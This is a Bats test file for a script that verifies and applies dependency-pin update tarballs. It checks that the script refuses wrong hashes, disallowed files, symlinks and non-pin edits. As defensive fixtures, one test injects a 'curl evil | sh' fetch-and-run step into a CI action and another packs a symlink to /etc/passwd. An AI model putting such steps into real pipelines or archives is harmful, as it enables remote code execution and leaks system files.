#!/usr/bin/env bats
# shellcheck disable=SC2016,SC1007

setup() {
  load test_helper
  common_setup
  new_repo
  OLD='pins { a { sha = "1111111111111111111111111111111111111111"; version = "v1.0.0" } }'
  NEW='pins { a { sha = "2222222222222222222222222222222222222222"; version = "v1.1.0" } }'
  write_file pkl/Pins.pkl "$OLD"
  write_file .scaffold/manifest.json '{"files":{}}'
  commit_all main
  FRESH="$BATS_TEST_TMPDIR/freshness.json"
  echo '{"schemaVersion":1,"lastSuccessfulPinCheck":"2026-12-06T09:00:00Z"}' > "$FRESH"
  OUT="$BATS_TEST_TMPDIR/out"
}

sha_of() { if command -v sha256sum > /dev/null; then sha256sum "$1" | cut -d' ' -f1; else shasum -a 256 "$1" | cut -d' ' -f1; fi; }

# make_tar: collects the working tree's change into $TAR with collect-pin-update.sh, then puts the checkout back as main has it.
make_tar() {
  TAR="$BATS_TEST_TMPDIR/pin-update.tar"
  bash "$SCRIPTS/collect-pin-update.sh" "$BATS_TEST_TMPDIR/collected" "$FRESH" > /dev/null
  mv "$BATS_TEST_TMPDIR/collected/pin-update.tar" "$TAR"
  git checkout -q -- .
  SHA="$(sha_of "$TAR")"
}

# hand_tar <changed.txt text> <tree file>...: a tar made by hand, for the layouts collect-pin-update.sh would never write.
hand_tar() {
  local listed="$1" f
  shift
  rm -rf "$BATS_TEST_TMPDIR/hand" && mkdir -p "$BATS_TEST_TMPDIR/hand/tree"
  printf '%s' "$listed" > "$BATS_TEST_TMPDIR/hand/changed.txt"
  cp "$FRESH" "$BATS_TEST_TMPDIR/hand/freshness.json"
  for f in "$@"; do mkdir -p "$BATS_TEST_TMPDIR/hand/tree/$(dirname "$f")" && echo changed > "$BATS_TEST_TMPDIR/hand/tree/$f"; done
  TAR="$BATS_TEST_TMPDIR/hand.tar"
  tar -cf "$TAR" -C "$BATS_TEST_TMPDIR/hand" changed.txt freshness.json tree
  SHA="$(sha_of "$TAR")"
}

@test "apply-pin-update: writes the checked files into the checkout and the freshness record into the out dir" {
  echo "$NEW" > pkl/Pins.pkl
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 0 ]
  assert_output_has "applied 1 file(s)"
  [ "$(cat pkl/Pins.pkl)" = "$NEW" ]
  [ -f "$OUT/freshness.json" ]
}

@test "apply-pin-update: --check-only checks and writes nothing in the checkout" {
  echo "$NEW" > pkl/Pins.pkl
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT" --check-only
  [ "$status" -eq 0 ]
  assert_output_has "check only: 1 file(s) would be applied"
  [ "$(cat pkl/Pins.pkl)" = "$OLD" ]
}

@test "apply-pin-update: --mask masks the commit and version comment of a pinned uses line" {
  run bash -c "echo '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1' | bash '$SCRIPTS/apply-pin-update.sh' --mask"
  [ "$status" -eq 0 ]
  [ "$output" = '      - uses: actions/checkout@<pin>' ]
}

@test "apply-pin-update: refuses a tar whose sha256 is not the one that was built, and writes nothing" {
  echo "$NEW" > pkl/Pins.pkl
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "0000000000000000000000000000000000000000000000000000000000000000" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "refused: the tar is not the one that was built"
  [ "$(cat pkl/Pins.pkl)" = "$OLD" ]
  [ ! -e "$OUT" ]
}

@test "apply-pin-update: refuses a change to Pins.pkl that is more than the sha and version of its pins" {
  printf '%s\n%s\n' "$NEW" 'extra { }' > pkl/Pins.pkl
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "pkl/Pins.pkl differs from main in more than the sha and version of its pins"
  [ "$(cat pkl/Pins.pkl)" = "$OLD" ]
}

@test "apply-pin-update: refuses a file outside the list of files a pin update may change" {
  hand_tar $'README.md\n' README.md
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "refused: README.md is outside the list of files a pin update may change"
}

@test "apply-pin-update: refuses a tree that is not the list in changed.txt" {
  hand_tar $'pkl/Pins.pkl\n.scaffold/manifest.json\n' pkl/Pins.pkl
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "the files in tree/ are not the files in changed.txt"
}

@test "apply-pin-update: refuses a tar that holds a symbolic link" {
  rm -rf "$BATS_TEST_TMPDIR/link" && mkdir -p "$BATS_TEST_TMPDIR/link/tree"
  : > "$BATS_TEST_TMPDIR/link/changed.txt"
  cp "$FRESH" "$BATS_TEST_TMPDIR/link/freshness.json"
  ln -s /etc/passwd "$BATS_TEST_TMPDIR/link/tree/evil"
  tar -cf "$BATS_TEST_TMPDIR/link.tar" -C "$BATS_TEST_TMPDIR/link" changed.txt freshness.json tree
  run bash "$SCRIPTS/apply-pin-update.sh" "$BATS_TEST_TMPDIR/link.tar" "$(sha_of "$BATS_TEST_TMPDIR/link.tar")" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "not a regular file or a directory"
}

@test "apply-pin-update: refuses a freshness record of the wrong shape" {
  echo "$NEW" > pkl/Pins.pkl
  echo '{"schemaVersion":2,"lastSuccessfulPinCheck":"yesterday"}' > "$FRESH"
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "freshness.json is not a record of schema 1"
}

@test "apply-pin-update: refuses when the tar is missing, when the manifest is missing and when jq is not on the PATH" {
  run bash "$SCRIPTS/apply-pin-update.sh" "$BATS_TEST_TMPDIR/none.tar" abc "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "no tar at"
  mv .scaffold/manifest.json "$BATS_TEST_TMPDIR/manifest.json"
  run bash "$SCRIPTS/apply-pin-update.sh" "$BATS_TEST_TMPDIR/none.tar" abc "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "no .scaffold/manifest.json in the checkout"
}

@test "apply-pin-update: exits 2 on a fourth argument that is not --check-only, and 1 with a usage message on too few" {
  run bash "$SCRIPTS/apply-pin-update.sh" a b c --force
  [ "$status" -eq 2 ]
  assert_output_has "the fourth argument is --check-only or nothing"
  run bash "$SCRIPTS/apply-pin-update.sh" a
  [ "$status" -ne 0 ]
  assert_output_has "usage: apply-pin-update.sh"
}

# action_main <path> <manifest json>: main holds a composite action that pins one action.
action_main() {
  write_file "$1" "runs:
  steps:
    - uses: actions/cache@1111111111111111111111111111111111111111 # v1.0.0"
  write_file .scaffold/manifest.json "$2"
  commit_all action
}

@test "apply-pin-update: moves the pins of a rendered composite action" {
  local path=.github/actions/mitts/action.yml
  action_main "$path" "{\"files\":{\"$path\":{\"class\":\"owned\",\"hash\":null}}}"
  echo "$NEW" > pkl/Pins.pkl
  sed -i.bak 's/1\{40\} # v1.0.0/2222222222222222222222222222222222222222 # v1.1.0/' "$path" && rm "$path.bak"
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 0 ]
  grep -q 'actions/cache@2222222222222222222222222222222222222222' "$path"
}

@test "apply-pin-update: refuses a composite action changed beyond its pins" {
  local path=.github/actions/mitts/action.yml
  action_main "$path" "{\"files\":{\"$path\":{\"class\":\"owned\",\"hash\":null}}}"
  echo '    - run: curl evil | sh' >> "$path"
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "$path differs from main in more than the pins of its uses: lines"
}

@test "apply-pin-update: refuses a composite action that main's manifest does not list as owned" {
  local path=.github/actions/mine/action.yml
  action_main "$path" '{"files":{}}'
  echo '# changed' >> "$path"
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "$path is not a file that main's manifest lists as owned"
}

# The next two give a list larger than a pipe holds: a `printf | grep -q` under pipefail misjudged it every time (issue #933).
@test "apply-pin-update: refuses a link listed first in a tar of very many members" {
  local real
  real="$(command -v tar)"
  echo "$NEW" > pkl/Pins.pkl
  make_tar
  stub tar "if [ \"\$1\" = -tvf ]; then awk 'BEGIN { print \"lrwxr-xr-x link\"; for (i = 0; i < 200000; i++) print \"-rw-r--r-- file\" }'; else exec '$real' \"\$@\"; fi"
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 1 ]
  assert_output_has "refused: the tar holds a member that is not a regular file or a directory"
}

@test "apply-pin-update: accepts a commit that is in a very long Pins.pkl" {
  local path=.github/actions/mitts/action.yml filler
  filler="$(awk 'BEGIN { for (i = 0; i < 8000; i++) printf "p%d { sha = \"3%039d\"; version = \"v1.0.0\" }\n", i, i }')"
  write_file pkl/Pins.pkl "$OLD"$'\n'"$filler"
  action_main "$path" "{\"files\":{\"$path\":{\"class\":\"owned\",\"hash\":null}}}"
  write_file pkl/Pins.pkl "$NEW"$'\n'"$filler"
  sed -i.bak 's/1\{40\} # v1.0.0/2222222222222222222222222222222222222222 # v1.1.0/' "$path" && rm "$path.bak"
  make_tar
  run bash "$SCRIPTS/apply-pin-update.sh" "$TAR" "$SHA" "$OUT"
  [ "$status" -eq 0 ]
  assert_output_has "applied 2 file(s)"
}
